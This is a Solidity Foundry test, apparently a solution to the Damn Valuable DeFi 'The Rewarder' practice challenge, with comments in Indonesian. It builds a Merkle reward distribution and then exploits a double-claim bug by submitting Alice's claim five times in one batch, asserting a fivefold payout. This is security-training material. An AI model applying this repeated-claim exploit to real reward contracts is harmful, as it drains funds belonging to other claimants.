// SPDX-License-Identifier: MIT
pragma solidity =0.8.25;

import {Test, console} from "forge-std/Test.sol";
import {DamnValuableToken} from "../../src/DamnValuableToken.sol";
import {TheRewarderDistributor, Claim, IERC20} from "../../src/the-rewarder/TheRewarderDistributor.sol";
import {Merkle} from "murky/Merkle.sol";

contract TheRewarderTest is Test {
    DamnValuableToken dvt;
    TheRewarderDistributor distributor;
    Merkle merkleDvt;

    address player = address(0x1337);
    address alice = address(0x1);
    
    uint256 constant ALICE_DVT_AMOUNT = 11524763827831882;
    bytes32[] leavesDvt; // Deklarasi global untuk leaves

    function setUp() public {
        // 1. Deploy token DVT dan Distributor
        dvt = new DamnValuableToken();
        distributor = new TheRewarderDistributor();

        // 2. Bikin Merkle Tree palsu yang isinya Alice dan 1 address palsu
        bytes32 aliceDvtLeaf = keccak256(abi.encodePacked(alice, ALICE_DVT_AMOUNT));
        address fakeAddress = address(0x999);
        uint256 fakeAmount = 1000;
        bytes32 fakeLeaf = keccak256(abi.encodePacked(fakeAddress, fakeAmount));

        merkleDvt = new Merkle();
        leavesDvt = new bytes32[](2);
        leavesDvt[0] = aliceDvtLeaf;
        leavesDvt[1] = fakeLeaf; 
        bytes32 rootDvt = merkleDvt.getRoot(leavesDvt);

        // 3. Setup distribusi
        vm.startPrank(address(this));
        dvt.approve(address(distributor), type(uint256).max);
        distributor.createDistribution(IERC20(address(dvt)), rootDvt, 1000000e18); 
        vm.stopPrank();
    }

    function test_theRewarder() public {
        vm.startPrank(alice); 
        
        uint256 spamCount = 5;
        Claim[] memory claims = new Claim[](spamCount);
        IERC20[] memory tokens = new IERC20[](1);
        tokens[0] = IERC20(address(dvt));

        // Ambil proof untuk Alice (index 0)
        bytes32[] memory aliceProof = merkleDvt.getProof(leavesDvt, 0);

        for (uint256 i = 0; i < spamCount; i++) {
            claims[i] = Claim({
                batchNumber: 0, 
                amount: ALICE_DVT_AMOUNT,
                tokenIndex: 0,
                proof: aliceProof
            });
        }

        // Eksekusi spam 5x (ini akan memicu bug _setClaimed)
        distributor.claimRewards(claims, tokens);

        vm.stopPrank();
        
        // Pastikan saldo Alice bertambah 5x lipat (Bukti Bug)
        assertEq(dvt.balanceOf(alice), ALICE_DVT_AMOUNT * spamCount);
    }
}